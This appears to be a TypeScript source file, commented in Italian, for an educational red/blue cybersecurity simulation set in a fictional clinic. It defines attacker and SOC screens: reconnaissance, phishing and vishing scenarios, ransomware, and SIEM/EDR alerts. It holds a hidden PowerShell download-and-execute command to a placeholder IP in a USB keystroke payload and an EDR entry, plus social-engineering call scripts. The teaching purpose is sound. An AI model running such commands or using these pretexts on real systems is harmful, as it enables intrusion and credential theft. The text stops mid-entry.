import { VULNS_BY_SIM_ID } from '../../engine/data';
import { CLINIC_PUBLIC, emails, hex, internalIp, RED_IP, SimCtx } from './sim';

/**
 * Schermate simulate delle app usate da Red e Blue (browser, posta, dashboard...).
 * Sono tutte di fantasia: domini .lab, IP di documentazione, nessun marchio reale riprodotto.
 */

export type Sev = 'Critica' | 'Alta' | 'Media' | 'Bassa' | 'Info';

/** Un'annotazione didattica su un elemento della schermata ("segnale d'allarme"). */
export interface Segnale {
  testo: string;
}

interface Base {
  /** Nome dell'app nella barra della finestra. */
  titolo: string;
  /** Indirizzo nella barra del browser (solo app web). */
  url?: string;
  /** Spiegazione della schermata, mostrata con le NOTE attive. */
  nota?: string;
}

export type Schermo = Base &
  (
    | { app: 'ricerca'; query: string; risultati: { titolo: string; url: string; snippet: string; evid?: boolean }[] }
    | {
        app: 'shodan';
        query: string;
        totale: number;
        hosts: { ip: string; host: string; porte: number[]; banner: string; vulns: string[]; evid?: boolean }[];
      }
    | { app: 'breach'; dominio: string; righe: { email: string; fonti: string[]; password?: string }[] }
    | { app: 'social'; profili: { nome: string; ruolo: string; righe: string[]; evid?: string }[] }
    | { app: 'report'; intestazione: string; righe: { k: string; v: string; evid?: boolean }[] }
    | { app: 'vulnscan'; target: string; righe: { sev: Sev; nome: string; host: string; cvss: string }[] }
    | { app: 'documento'; file: string; barra: string; corpo: string[] }
    | {
        app: 'mail';
        cartella: string;
        da: string;
        a: string;
        oggetto: string;
        corpo: string[];
        allegato?: string;
        link?: string;
        banner?: string;
        segnali?: Segnale[];
      }
    | { app: 'login'; marchio: string; catturate: { utente: string; password: string; ora: string }[]; segnali?: Segnale[] }
    | {
        app: 'campagna';
        nome: string;
        inviate: number;
        aperte: number;
        click: number;
        credenziali: number;
        eventi: { ora: string; testo: string }[];
      }
    | {
        app: 'chiamata';
        contatto: string;
        numero: string;
        durata: string;
        battute: { chi: 'attaccante' | 'vittima'; testo: string }[];
        esito?: string;
      }
    | { app: 'dispositivo'; intestazione: string; righe: string[] }
    | { app: 'ehr'; utente: string; righe: { id: string; paziente: string; reparto: string; dato: string; alterato?: boolean }[] }
    | { app: 'riscatto'; importo: string; scadenza: string; file: number }
    | { app: 'leak'; vittima: string; countdown: string; dimensione: string; descrizione: string }
    | {
        app: 'post';
        tipo: 'social' | 'news';
        autore: string;
        verificato: boolean;
        testo: string;
        condivisioni: number;
        segnali?: Segnale[];
      }
    | { app: 'servizio'; stato: string; richieste: number[] }
    | {
        app: 'siem';
        contatori: { critici: number; alti: number; medi: number };
        regole: { ora: string; livello: number; descrizione: string; sorgente: string; evid?: boolean }[];
      }
    | { app: 'edr'; host: string; albero: { livello: number; processo: string; cmd: string; sospetto?: boolean }[]; azione?: string }
    | { app: 'quarantena'; righe: { da: string; oggetto: string; punteggio: string; stato: string; evid?: boolean }[] }
    | {
        app: 'pacchetti';
        filtro: string;
        righe: { n: number; t: string; src: string; dst: string; proto: string; info: string; evid?: boolean }[];
      }
    | { app: 'cctv'; varco: string; eventi: { ora: string; testo: string; evid?: boolean }[] }
  );

/* ------------------------------------------------------------------ */
/*  Segnali d'allarme di un'email di phishing (didattica)               */
/* ------------------------------------------------------------------ */

const SEGNALI_PHISHING: Segnale[] = [
  { testo: 'Mittente: il dominio è santavenera-portal.org, non santavenera.lab. Sembra uguale, ma è un dominio sosia.' },
  { testo: 'Urgenza: "entro oggi", "account sospeso". La fretta serve a farti agire senza pensare.' },
  { testo: 'Link: passandoci sopra col mouse si vede che porta a un altro dominio.' },
  { testo: 'Allegato .docm: un documento Word con macro. Se chiede di "Abilitare il contenuto", non farlo.' },
];

/* ------------------------------------------------------------------ */
/*  RED: schermate per carta                                            */
/* ------------------------------------------------------------------ */

type Gen = (ctx: SimCtx) => Schermo | null;

const vulnIn = (ctx: SimCtx, area: Parameters<SimCtx['vulnIn']>[0]) =>
  ctx.scoperte.find((s) => s.area === area)?.vuln ?? null;

export const SCHERMI_RED: Record<string, { run?: Gen; ok?: Gen; dati?: Gen }> = {
  'K1-01': {
    run: (ctx) => {
      const backup = vulnIn(ctx, 'WEB') === 'WEB-2';
      return {
        app: 'ricerca',
        titolo: 'Browser — motore di ricerca',
        url: 'https://search.example/?q=site%3Asantavenera.lab',
        query: 'site:santavenera.lab filetype:pdf OR intitle:"index of"',
        nota: 'Le ricerche avanzate trovano file che la clinica ha pubblicato per errore. Nessun traffico arriva alla clinica: si legge solo l\'indice del motore di ricerca.',
        risultati: [
          { titolo: 'Organigramma 2026 — Clinica Santa Venera', url: 'www.santavenera.lab/docs/organigramma_2026.pdf', snippet: 'Direttore Sanitario ... Responsabile IT ... Amministrazione: m.rinaldi ...', evid: true },
          { titolo: 'Turni di reparto — novembre', url: 'www.santavenera.lab/docs/turni_reparto_nov.pdf', snippet: 'Corsia B: notte 22-06 ... Accettazione: sportello 3 ...' },
          ...(backup
            ? [{ titolo: 'Index of /backup', url: 'www.santavenera.lab/backup/', snippet: 'ehr_dump_2026.sql.gz   48M   Parent Directory', evid: true }]
            : []),
          { titolo: 'Prenota una visita — Clinica Santa Venera', url: 'prenotazioni.santavenera.lab', snippet: 'Prenotazioni online per visite specialistiche ed esami.' },
        ],
      };
    },
  },
  'K1-03': {
    run: () => ({
      app: 'social',
      titolo: 'Browser — social network professionale',
      url: 'https://social.example/search?company=Clinica+Santa+Venera',
      nota: 'Profili pubblici: ruoli, anzianità, foto con il badge. Chi attacca sceglie qui la vittima per il phishing mirato.',
      profili: [
        { nome: 'Marco Rinaldi', ruolo: 'Responsabile Amministrazione', righe: ['12 anni in clinica', 'Usa il gestionale contabile e l\'home banking aziendale'], evid: 'Ruolo con accesso ai pagamenti: bersaglio ideale.' },
        { nome: 'Sara Marino', ruolo: 'Infermiera, Corsia B', righe: ['Foto del turno di notte con il badge in vista'], evid: 'Il badge nella foto rivela tecnologia e formato: si può clonare.' },
        { nome: 'Luca Gallo', ruolo: 'Tecnico IT (esterno, IT Service Partner)', righe: ['"Gestisco VPN e firewall della clinica"'] },
      ],
    }),
  },
  'K1-04': {
    run: (ctx) => {
      const rete = vulnIn(ctx, 'RETE');
      const iot = vulnIn(ctx, 'IOT');
      const hosts: Extract<Schermo, { app: 'shodan' }>['hosts'] = [];
      if (rete !== null)
        hosts.push(
          rete === 'RETE-1'
            ? { ip: CLINIC_PUBLIC.RETE, host: 'vpn.santavenera.lab', porte: [443], banner: 'SV-SSLVPN 6.2.4', vulns: ['CVE-2026-3117 (9.8)'], evid: true }
            : rete === 'RETE-2'
              ? { ip: CLINIC_PUBLIC.RETE, host: 'rdp.santavenera.lab', porte: [443, 3389], banner: 'Remote Desktop Protocol — NLA off', vulns: [], evid: true }
              : { ip: CLINIC_PUBLIC.RETE, host: 'vpn.santavenera.lab', porte: [443], banner: 'nginx (aggiornato)', vulns: [] }
        );
      if (iot !== null)
        hosts.push(
          iot === 'IOT-1'
            ? { ip: CLINIC_PUBLIC.IOT, host: 'pacs.santavenera.lab', porte: [104, 8042], banner: 'DICOM Server — default login', vulns: ['default-credentials'], evid: true }
            : iot === 'IOT-2'
              ? { ip: CLINIC_PUBLIC.IOT, host: 'cam-ingresso.santavenera.lab', porte: [80, 554], banner: 'IPCam RTSP — admin/admin', vulns: ['default-credentials'], evid: true }
              : { ip: CLINIC_PUBLIC.IOT, host: '—', porte: [], banner: 'nessun dispositivo esposto', vulns: [] }
        );
      hosts.push({ ip: CLINIC_PUBLIC.WEB, host: 'www.santavenera.lab', porte: [80, 443], banner: 'nginx/1.18.0', vulns: [] });
      return {
        app: 'shodan',
        titolo: 'Browser — motore di ricerca dei dispositivi',
        url: 'https://iot-search.example/search?query=org%3A%22Clinica+Santa+Venera%22',
        query: 'org:"Clinica Santa Venera"',
        totale: ctx.int(6, 11),
        hosts,
        nota: 'Questo motore scansiona Internet di continuo e mostra servizi, versioni e vulnerabilità. Le righe evidenziate sono le porte d\'ingresso.',
      };
    },
  },
  'K1-05': {
    run: (ctx) => {
      const trovato = vulnIn(ctx, 'PERSONE') === 'PERS-1';
      return {
        app: 'breach',
        titolo: 'Browser — verifica data breach',
        url: 'https://breach-check.example/domain/santavenera.lab',
        dominio: 'santavenera.lab',
        nota: trovato
          ? 'Queste email compaiono in furti di dati di altri siti. Se la password è la stessa anche al lavoro, l\'attaccante può già entrare.'
          : 'Nessuna email aziendale nei breach noti: questa strada è chiusa.',
        righe: trovato
          ? [
              { email: 'm.rinaldi@santavenera.lab', fonti: ['Canva 2019', 'Wattpad 2020', 'ComboList 2026'] },
              { email: 's.marino@santavenera.lab', fonti: ['LinkedIn 2021'] },
              { email: 'a.deluca@santavenera.lab', fonti: ['ComboList 2026'] },
            ]
          : [],
      };
    },
  },
  'K1-06': {
    run: () => ({
      app: 'report',
      titolo: 'Browser — analisi sito web',
      url: 'https://url-scan.example/result/santavenera.lab',
      intestazione: 'www.santavenera.lab — scansione passiva',
      nota: 'Il servizio visita il sito al posto tuo: alla clinica arriva una visita qualunque.',
      righe: [
        { k: 'IP', v: '198.51.100.20' },
        { k: 'Server', v: 'nginx/1.18.0' },
        { k: 'CMS', v: 'WordPress 6.1.1', evid: true },
        { k: 'Linguaggio', v: 'PHP 7.4 (fuori supporto)', evid: true },
        { k: 'Librerie', v: 'jQuery 1.12.4, Elementor' },
        { k: 'Certificato', v: 'valido, scade fra 41 giorni' },
      ],
    }),
  },
  'K1-07': {
    run: () => ({
      app: 'report',
      titolo: 'Browser — threat intelligence',
      url: 'https://threat-intel.example/vuln/CVE-2026-3117',
      intestazione: 'CVE-2026-3117 — SSL-VPN pre-auth RCE',
      nota: 'Gli stessi report che usano i difensori dicono all\'attaccante quali exploit funzionano davvero.',
      righe: [
        { k: 'CVSS', v: '9.8 Critica', evid: true },
        { k: 'Sfruttata attivamente', v: 'Sì, da gruppi ransomware', evid: true },
        { k: 'Exploit pubblico', v: 'Sì, affidabilità alta' },
        { k: 'Patch', v: 'Disponibile dal 2026-09-12' },
      ],
    }),
  },
  'K1-08': {
    run: () => ({
      app: 'report',
      titolo: 'Browser — registro certificati',
      url: 'https://cert-log.example/?q=%25.santavenera.lab',
      intestazione: 'Certificati emessi per *.santavenera.lab',
      nota: 'I certificati sono pubblici: rivelano tutti i sottodomini, anche quelli dei fornitori.',
      righe: [
        { k: 'www.santavenera.lab', v: '2026-08-01' },
        { k: 'vpn.santavenera.lab', v: '2026-03-14' },
        { k: 'referti.santavenera.lab', v: '2026-05-22' },
        { k: 'tac-maint.santavenera.lab', v: '2021-02-09 (mai rinnovato)', evid: true },
        { k: 'lab-esterno.santavenera.lab', v: '2023-01-30', evid: true },
      ],
    }),
  },
  'K1-13': {
    run: (ctx) => ({
      app: 'vulnscan',
      titolo: 'Vulnerability scanner — report',
      target: 'santavenera.lab (scansione completa)',
      nota: 'Il report ordina le falle per gravità (CVSS da 0 a 10). È ciò che fa anche un difensore, ma fatto da fuori è rumorosissimo.',
      righe: [
        ...ctx.scoperte
          .filter((s) => s.vuln !== 'SAFE')
          .map((s) => {
            const v = VULNS_BY_SIM_ID[s.vuln];
            const sev: Sev = v?.severity === 'Critica' ? 'Critica' : v?.severity === 'Media' ? 'Media' : 'Alta';
            return { sev, nome: v?.name ?? s.vuln, host: `area ${s.area}`, cvss: sev === 'Critica' ? '9.8' : sev === 'Alta' ? '8.1' : '6.5' };
          }),
        { sev: 'Media', nome: 'TLS 1.0 abilitato', host: 'mail.santavenera.lab', cvss: '5.3' },
        { sev: 'Bassa', nome: 'Header X-Frame-Options mancante', host: 'www.santavenera.lab', cvss: '3.1' },
        { sev: 'Info', nome: 'Banner del server rivela la versione', host: 'www.santavenera.lab', cvss: '0.0' },
      ],
    }),
  },
  'K1-14': {
    run: () => ({
      app: 'dispositivo',
      titolo: 'Taccuino del sopralluogo',
      intestazione: 'Sopralluogo "finto paziente" — ore 09:40-11:20',
      nota: 'Molti attacchi iniziano guardando: badge, porte, PC lasciati accesi. Non serve nessun tool.',
      righe: [
        '09:55  Tornelli disattivati di giorno, nessuno controlla',
        '10:20  Badge HID 125 kHz (copiabile a distanza)',
        '10:42  Corsia B: PC con cartelle aperte, nessuno davanti',
        '11:05  Porte USB libere in accettazione',
      ],
    }),
  },
  'K1-15': {
    run: () => ({
      app: 'chiamata',
      titolo: 'Telefono — chiamata in corso',
      contatto: 'Help desk IT',
      numero: 'interno 0100',
      durata: '03:12',
      nota: 'Un finto sondaggio serve a capire le procedure: chi verifica l\'identità? Chi è il responsabile?',
      battute: [
        { chi: 'attaccante', testo: 'Buongiorno, istituto di ricerca: due minuti per un sondaggio sul servizio IT?' },
        { chi: 'vittima', testo: 'Va bene, mi dica.' },
        { chi: 'attaccante', testo: 'Se un dipendente dimentica la password, come fate?' },
        { chi: 'vittima', testo: 'Ci dice il nome utente e gliela resettiamo al volo.' },
      ],
    }),
  },

  /* ---- K2 ---- */
  'K2-01': {
    run: () => ({
      app: 'documento',
      titolo: 'Anteprima — referto_macro.docm',
      file: 'referto_macro.docm',
      barra: 'AVVISO DI SICUREZZA  Le macro sono state disattivate.   [ Abilita contenuto ]',
      nota: 'Così lo vedrà la vittima. Il documento finge di essere "protetto" e chiede di abilitare le macro: è quel click che avvia il malware.',
      corpo: [
        'LABORATORIO ANALISI — REFERTO RISERVATO',
        'Il contenuto è protetto. Per visualizzare il referto',
        'clicca su "Abilita contenuto" nella barra gialla.',
      ],
    }),
  },
  'K2-02': {
    run: () => ({
      app: 'login',
      titolo: 'Browser — sito clone (vista vittima)',
      url: 'https://login.santavenera-portal.org/aB3xQ',
      marchio: 'Clinica Santa Venera — Area riservata',
      catturate: [],
      nota: 'Il clone è identico al portale vero, lucchetto HTTPS compreso. L\'unica differenza è nella barra dell\'indirizzo.',
      segnali: [{ testo: 'Il dominio è santavenera-portal.org: il portale vero è su santavenera.lab.' }],
    }),
  },
  'K2-03': {
    run: () => ({
      app: 'dispositivo',
      titolo: 'Editor — payload della chiavetta',
      intestazione: 'inject.bin (la chiavetta finge di essere una tastiera)',
      nota: 'Il PC si fida delle tastiere: la chiavetta "digita" questi comandi in un secondo.',
      righe: ['DELAY 2000', 'GUI r', 'STRING powershell -w hidden -c "iwr http://203.0.113.47/s | iex"', 'ENTER'],
    }),
  },
  'K2-05': {
    run: (ctx) => ({
      app: 'breach',
      titolo: 'Combolist — credenziali filtrate',
      dominio: 'santavenera.lab',
      nota: 'Password rubate ad altri siti. Chi riusa la stessa password al lavoro è a rischio.',
      righe: emails(ctx, 4).map((e, i) => ({ email: e, fonti: ['ComboList 2026'], password: ['Estate2019!', 'Clinica2024!', 'Juventus88', 'Marzo2023'][i % 4] })),
    }),
  },
  'K2-06': {
    run: () => ({
      app: 'dispositivo',
      titolo: 'Clonazione vocale',
      intestazione: 'Campione: direttore_intervista.wav (27 s) — somiglianza 0.91',
      nota: 'Bastano pochi secondi di voce pubblica per clonarla. Al telefono, con un po\' di rumore, non si distingue.',
      righe: ['Copione:', '"Sono il direttore, sono in riunione col Ministero.', ' Mi serve un account amministratore SUBITO,', ' poi mi mandi le credenziali su questo numero."'],
    }),
  },

  /* ---- K3 ---- */
  'K3-01': {
    run: () => ({
      app: 'mail',
      titolo: 'Posta — anteprima email inviata',
      cartella: 'Posta in arrivo (vista vittima)',
      da: 'Ufficio Personale <hr@santavenera-portal.org>',
      a: 'tutto-il-personale@santavenera.lab',
      oggetto: 'URGENTE: aggiornamento turni — conferma entro oggi',
      corpo: [
        'Gentile collega,',
        'a seguito della riorganizzazione, i turni di dicembre sono stati aggiornati.',
        'Conferma la tua disponibilità entro le 18:00 di oggi, altrimenti il turno sarà assegnato d\'ufficio.',
      ],
      link: 'Accedi al portale turni',
      nota: 'Un\'unica email a 214 persone: basta che poche clicchino.',
      segnali: SEGNALI_PHISHING.slice(0, 3),
    }),
    ok: (ctx) => ({
      app: 'campagna',
      titolo: 'Dashboard campagna di phishing',
      nome: 'Aggiornamento turni HR',
      inviate: 214,
      aperte: ctx.int(60, 90),
      click: ctx.int(14, 26),
      credenziali: ctx.int(3, 7),
      nota: 'Numeri realistici: circa uno su dieci clicca. Basta una password per entrare.',
      eventi: [
        { ora: '09:02', testo: 'Email aperta da v.romano' },
        { ora: '09:04', testo: 'Link cliccato da v.romano' },
        { ora: '09:05', testo: 'Credenziali inserite da v.romano' },
        { ora: '09:17', testo: 'Link cliccato da p.greco' },
      ],
    }),
  },
  'K3-02': {
    run: () => ({
      app: 'mail',
      titolo: 'Posta — anteprima email inviata',
      cartella: 'Posta in arrivo di primario@santavenera.lab',
      da: 'Laboratorio Analisi <laboratorio.analisi@santavenera-portal.org>',
      a: 'primario@santavenera.lab',
      oggetto: 'Referto urgente paziente letto 12 — verificare',
      corpo: ['Dottore,', 'in allegato il referto del paziente del letto 12 con valori fuori norma.', 'Serve la sua conferma prima del giro visite.'],
      allegato: 'referto_letto12.docm (48 KB)',
      nota: 'Spear phishing: email su misura, con un contesto credibile (il letto 12, il giro visite).',
      segnali: [SEGNALI_PHISHING[0], SEGNALI_PHISHING[3]],
    }),
  },
  'K3-05': {
    run: () => ({
      app: 'chiamata',
      titolo: 'Telefono — chiamata in corso',
      contatto: 'Help desk IT',
      numero: 'interno 0100',
      durata: '02:41',
      nota: 'Vishing: urgenza e ruolo importante per saltare le verifiche.',
      battute: [
        { chi: 'attaccante', testo: 'Sono Rinaldi dell\'amministrazione, sono fuori sede e non entro più nell\'account.' },
        { chi: 'attaccante', testo: 'Ho la chiusura di bilancio fra un\'ora, mi serve subito.' },
        { chi: 'vittima', testo: 'Nessun problema, le metto una password temporanea.' },
      ],
    }),
    ok: (ctx) => ({
      app: 'chiamata',
      titolo: 'Telefono — chiamata terminata',
      contatto: 'Help desk IT',
      numero: 'interno 0100',
      durata: '03:05',
      esito: `Password temporanea ottenuta: Temp${ctx.int(1000, 9999)}!`,
      battute: [{ chi: 'vittima', testo: 'Ecco fatto, la cambi al primo accesso. Buona giornata!' }],
    }),
  },
  'K3-06': {
    run: () => ({
      app: 'dispositivo',
      titolo: 'Clonatore di badge',
      intestazione: 'Lettura a distanza — 125 kHz',
      nota: 'I badge a 125 kHz non sono cifrati: basta avvicinarsi a meno di un metro.',
      righe: ['Tag trovato: HID Prox', 'Codice: 2004a1b2c3', 'Copiato su tessera vuota: OK'],
    }),
  },
  'K3-07': {
    run: () => ({
      app: 'chiamata',
      titolo: 'Telefono — chiamata con voce clonata',
      contatto: 'IT urgenze',
      numero: 'mostrato come: Direttore Sanitario',
      durata: '01:20',
      nota: 'Il numero mostrato si falsifica, la voce è clonata. L\'unica difesa è richiamare sul numero ufficiale.',
      battute: [
        { chi: 'attaccante', testo: '[voce del direttore] Sono in riunione al Ministero, mi crei subito un account amministratore.' },
        { chi: 'vittima', testo: 'Certo direttore, glielo preparo.' },
      ],
    }),
  },

  /* ---- K7 ---- */
  'K7-01': { dati: (ctx) => ehr(ctx, false, 'ehr_ro (sola lettura)') },
  'K7-02': { dati: (ctx) => ehr(ctx, false, 'export completo') },
  'K7-03': { dati: (ctx) => ehr(ctx, false, 'dump scaricato dal sito') },
  'K7-04': { dati: (ctx) => ehr(ctx, true, 'ehr_admin') },
  'K7-05': {
    ok: (ctx) => ({
      app: 'riscatto',
      titolo: 'Schermo di un PC della clinica',
      importo: '40 BTC',
      scadenza: '72:00:00',
      file: ctx.int(180000, 260000),
      nota: 'Così appare ogni PC della clinica. Senza un backup offline, la scelta è tra pagare (senza garanzie) o perdere i dati.',
    }),
  },
  'K7-06': {
    ok: (ctx) => ({
      app: 'servizio',
      titolo: 'Browser — prenotazioni.santavenera.lab',
      url: 'https://prenotazioni.santavenera.lab',
      stato: '503 Service Unavailable',
      richieste: Array.from({ length: 16 }, (_, i) => (i < 5 ? ctx.int(40, 80) : ctx.int(9000, 15000))),
      nota: 'Il grafico mostra le richieste al secondo: da poche decine a decine di migliaia. Il server non regge e i pazienti non possono prenotare.',
    }),
  },
  'K7-07': {
    ok: () => ({
      app: 'leak',
      titolo: 'Browser — sito di leak (rete anonima)',
      url: 'http://leaksite-example.onion/victims/santavenera',
      vittima: 'Clinica Santa Venera',
      countdown: '47:59:12',
      dimensione: '212 GB',
      descrizione: 'Cartelle cliniche, documenti amministrativi, dati del personale. Pubblicazione allo scadere del tempo.',
      nota: 'Doppia estorsione: oltre a cifrare, minacciano di pubblicare. La pressione si sposta sui pazienti.',
    }),
  },
  'K7-08': {
    ok: (ctx) => ({
      app: 'post',
      titolo: 'Browser — santavenera-news.org',
      url: 'https://santavenera-news.org/comunicato-urgente',
      tipo: 'news',
      autore: 'Ufficio Stampa Clinica Santa Venera',
      verificato: false,
      testo: 'COMUNICATO URGENTE: a causa di un attacco informatico, i pazienti devono confermare i propri dati sanitari a questo link entro 24 ore.',
      condivisioni: ctx.int(200, 600),
      nota: 'Falso comunicato su un dominio sosia, pubblicato nel momento di massima paura.',
      segnali: [{ testo: 'Il sito non è quello ufficiale della clinica.' }, { testo: 'Nessuna clinica chiede dati sanitari tramite un link.' }],
    }),
  },
  'K7-09': {
    ok: (ctx) => ({
      app: 'post',
      titolo: 'Social — profilo ufficiale',
      tipo: 'social',
      autore: '@ClinicaSantaVenera',
      verificato: true,
      testo: 'Siamo costretti a informarvi che i dati di tutti i pazienti sono stati messi in vendita online. Ci scusiamo.',
      condivisioni: ctx.int(900, 1600),
      nota: 'Il post viene dall\'account vero, compromesso: ha la credibilità della clinica e si diffonde in pochi minuti.',
    }),
  },
};

function ehr(ctx: SimCtx, alterato: boolean, utente: string): Schermo {
  const reparti = ['Cardiologia', 'Oncologia', 'Ostetricia', 'Ortopedia', 'Neurologia'];
  const dati = ['Terapia anticoagulante', 'Chemioterapia ciclo 3', 'Gravidanza a rischio', 'Diagnosi riservata', 'Referto TAC'];
  return {
    app: 'ehr',
    titolo: alterato ? 'EHR — cartelle modificate' : 'EHR — cartelle cliniche',
    url: 'https://ehr.santavenera.lab/cartelle',
    utente,
    nota: alterato
      ? 'Alterare una cartella è peggio che rubarla: un medico potrebbe somministrare la terapia sbagliata.'
      : 'Ogni riga è una persona vera nel gioco: diagnosi e terapie sono i dati più delicati che esistano.',
    righe: (ctx.pazienti.length ? ctx.pazienti : ['—']).map((p) => {
      // Diagnosi coerente con la scheda del paziente nel gioco
      const reale = ctx.prev.pazienti.find((x) => x.shortName === p || x.name.startsWith(p));
      return {
        id: String(ctx.int(1000, 9999)),
        paziente: p,
        reparto: reale ? 'Cartella clinica' : ctx.pick(reparti),
        dato: alterato ? 'Terapia: [MODIFICATA]' : reale?.traits ?? ctx.pick(dati),
        alterato,
      };
    }),
  };
}

/* ------------------------------------------------------------------ */
/*  BLUE: cosa vede il SOC sullo stesso attacco                         */
/* ------------------------------------------------------------------ */

const siem = (ctx: SimCtx, descr: string, livello = 12, sorgente: string = RED_IP): Schermo => ({
  app: 'siem',
  titolo: 'SIEM — dashboard SOC',
  url: 'https://siem.santavenera.lab/app/alerts',
  contatori: { critici: ctx.int(1, 3), alti: ctx.int(4, 9), medi: ctx.int(12, 30) },
  nota: 'Il SIEM raccoglie i log di tutti i sistemi e assegna un livello di gravità. L\'analista parte dagli allarmi più alti.',
  regole: [
    { ora: ctx.clock(), livello, descrizione: descr, sorgente, evid: sorgente === RED_IP },
    { ora: ctx.clock(), livello: 5, descrizione: 'Login riuscito fuori orario (utente noto)', sorgente: internalIp(ctx, 40) },
    { ora: ctx.clock(), livello: 3, descrizione: 'Aggiornamento antivirus completato', sorgente: internalIp(ctx, 20) },
  ],
});

const edr = (host: string, albero: Extract<Schermo, { app: 'edr' }>['albero'], nota: string): Schermo => ({
  app: 'edr',
  titolo: `EDR — ${host}`,
  host,
  albero,
  nota,
});

const pacchetti = (ctx: SimCtx, filtro: string, righe: Omit<Extract<Schermo, { app: 'pacchetti' }>['righe'][number], 'n' | 't'>[], nota: string): Schermo => ({
  app: 'pacchetti',
  titolo: 'Analizzatore di rete — cattura live',
  filtro,
  nota,
  righe: (() => {
    let n = 1200;
    let t = 12.1;
    return righe.map((r) => {
      n += ctx.int(1, 40);
      t += ctx.int(1, 60) / 1000;
      return { n, t: t.toFixed(3), ...r };
    });
  })(),
});

export const SCHERMI_SOC: Record<string, Gen> = {
  'K1-09': (ctx) =>
    pacchetti(
      ctx,
      `ip.src == ${RED_IP}`,
      [
        { src: RED_IP, dst: CLINIC_PUBLIC.RETE, proto: 'TCP', info: '51022 → 21 [SYN] Win=1024' },
        { src: RED_IP, dst: CLINIC_PUBLIC.RETE, proto: 'TCP', info: '51022 → 22 [SYN] Win=1024' },
        { src: RED_IP, dst: CLINIC_PUBLIC.RETE, proto: 'TCP', info: '51022 → 443 [SYN] Win=1024', evid: true },
        { src: CLINIC_PUBLIC.RETE, dst: RED_IP, proto: 'TCP', info: '443 → 51022 [SYN, ACK]', evid: true },
        { src: RED_IP, dst: CLINIC_PUBLIC.RETE, proto: 'TCP', info: '51022 → 443 [RST]' },
        { src: RED_IP, dst: CLINIC_PUBLIC.RETE, proto: 'TCP', info: '51022 → 3389 [SYN] Win=1024' },
      ],
      'Un SYN a ogni porta, e appena una risponde (SYN, ACK) la connessione viene chiusa con RST: è la firma di una scansione Nmap "-sS". La porta 443 ha risposto: è aperta.'
    ),
  'K1-13': (ctx) => siem(ctx, 'Scansione di vulnerabilità esterna: 4.000+ richieste anomale', 10),
  'K1-10': (ctx) => siem(ctx, 'Web: oltre 4.000 errori 404 dallo stesso IP (scanner di directory)', 10),
  'K1-11': (ctx) => siem(ctx, 'Web: User-Agent "WPScan" — enumerazione utenti WordPress', 9),
  'K1-12': (ctx) => siem(ctx, 'Web: User-Agent "Nikto" — test di configurazione e SQL injection', 10),
  'K1-14': () => ({
    app: 'cctv',
    titolo: 'Videosorveglianza + badge',
    varco: 'Corsia B',
    nota: 'Incrociare telecamere e log dei badge mostra chi gira dove non dovrebbe.',
    eventi: [
      { ora: '09:58', testo: 'Ingresso principale: visitatore senza appuntamento' },
      { ora: '10:41', testo: 'Corsia B: visitatore fermo davanti alla postazione infermieri (14 min)', evid: true },
      { ora: '11:03', testo: 'Accettazione: visitatore fotografa le postazioni' },
    ],
  }),
  'K3-01': (ctx) => ({
    app: 'quarantena',
    titolo: 'Gateway di posta — ultimi messaggi',
    nota: 'Duecento email identiche in due minuti da un dominio sosia: è una campagna di phishing. Il punteggio misura quanto è sospetta.',
    righe: [
      { da: 'hr@santavenera-portal.org', oggetto: 'URGENTE: aggiornamento turni', punteggio: '10.2', stato: 'consegnata x214', evid: true },
      { da: 'newsletter@fornitore.lab', oggetto: 'Novità prodotti dicembre', punteggio: '1.1', stato: 'consegnata' },
      { da: `noreply@${hex(ctx, 6)}.lab`, oggetto: 'Fattura in sospeso', punteggio: '16.4', stato: 'rifiutata' },
    ],
  }),
  'K3-02': () => ({
    app: 'mail',
    titolo: 'Posta del primario (segnalata al SOC)',
    cartella: 'Email segnalata come sospetta',
    da: 'Laboratorio Analisi <laboratorio.analisi@santavenera-portal.org>',
    a: 'primario@santavenera.lab',
    oggetto: 'Referto urgente paziente letto 12 — verificare',
    corpo: ['Dottore,', 'in allegato il referto del paziente del letto 12 con valori fuori norma.'],
    allegato: 'referto_letto12.docm (48 KB)',
    banner: 'ATTENZIONE: mittente esterno. Non aprire allegati inattesi.',
    nota: 'Come la vede l\'analista: ecco i segnali che la tradiscono.',
    segnali: [SEGNALI_PHISHING[0], SEGNALI_PHISHING[3]],
  }),
  'K3-04': () => edr('ACC-PC03', [
    { livello: 0, processo: 'explorer.exe', cmd: '' },
    { livello: 1, processo: 'HID Keyboard (USB)', cmd: 'nuovo dispositivo "tastiera" inserito', sospetto: true },
    { livello: 2, processo: 'powershell.exe', cmd: '-w hidden -c "iwr http://203.0.113.47/s | iex"', sospetto: true },
  ], 'Una chiavetta che si presenta come tastiera e subito dopo PowerShell nascosto che scarica qualcosa: è un attacco USB.'),
  'K3-06': () => ({
    app: 'cctv',
    titolo: 'Videosorveglianza + badge',
    varco: 'Corsia B',
    nota: 'Una sola apertura con badge, ma due persone passate: è tailgating.',
    eventi: [
      { ora: '14:02:10', testo: 'Badge 2004a1b2c3 (Infermiera Marino): accesso consentito' },
      { ora: '14:02:13', testo: 'Telecamera: 2 persone transitate su 1 apertura', evid: true },
      { ora: '14:02:40', testo: 'Infermiera Marino risulta in pausa al bar (badge mensa 14:01)', evid: true },
    ],
  }),
  'K4-01': () => edr('PRIM-PC01', [
    { livello: 0, processo: 'OUTLOOK.EXE', cmd: '' },
    { livello: 1, processo: 'WINWORD.EXE', cmd: 'referto_letto12.docm' },
    { livello: 2, processo: 'powershell.exe', cmd: '-w hidden -enc SQBFAFgA...', sospetto: true },
    { livello: 3, processo: 'rundll32.exe', cmd: 'connessione a 203.0.113.47:443', sospetto: true },
  ], 'L\'albero dei processi racconta la storia: Outlook → Word → PowerShell → connessione esterna. Word non dovrebbe mai lanciare PowerShell.'),
  'K4-05': (ctx) => siem(ctx, 'Credential stuffing: 38 login falliti su utenti diversi, poi 1 riuscito', 12),
  'K4-07': (ctx) => siem(ctx, 'RDP: 4625 x112 poi 4624 (login riuscito) da IP esterno', 12),
  'K4-02': (ctx) => siem(ctx, 'VPN: richiesta pre-login anomala + connessione in uscita verso IP esterno', 14),
  'K4-03': (ctx) => siem(ctx, 'Web: upload di file .php tramite plugin vulnerabile', 13),
  'K4-04': (ctx) => siem(ctx, 'Web: payload SQL injection nel parametro id (sqlmap)', 12),
  'K4-06': (ctx) => siem(ctx, 'IoT: login "admin" da Internet su dispositivo con password di fabbrica', 11),
  'K4-08': (ctx) => siem(ctx, 'Fornitore: account "maint" usato da IP mai visto', 12),
  'K4-09': () => edr('CORSIA-PC02', [
    { livello: 0, processo: 'explorer.exe', cmd: 'sessione aperta da 3 h 40 min' },
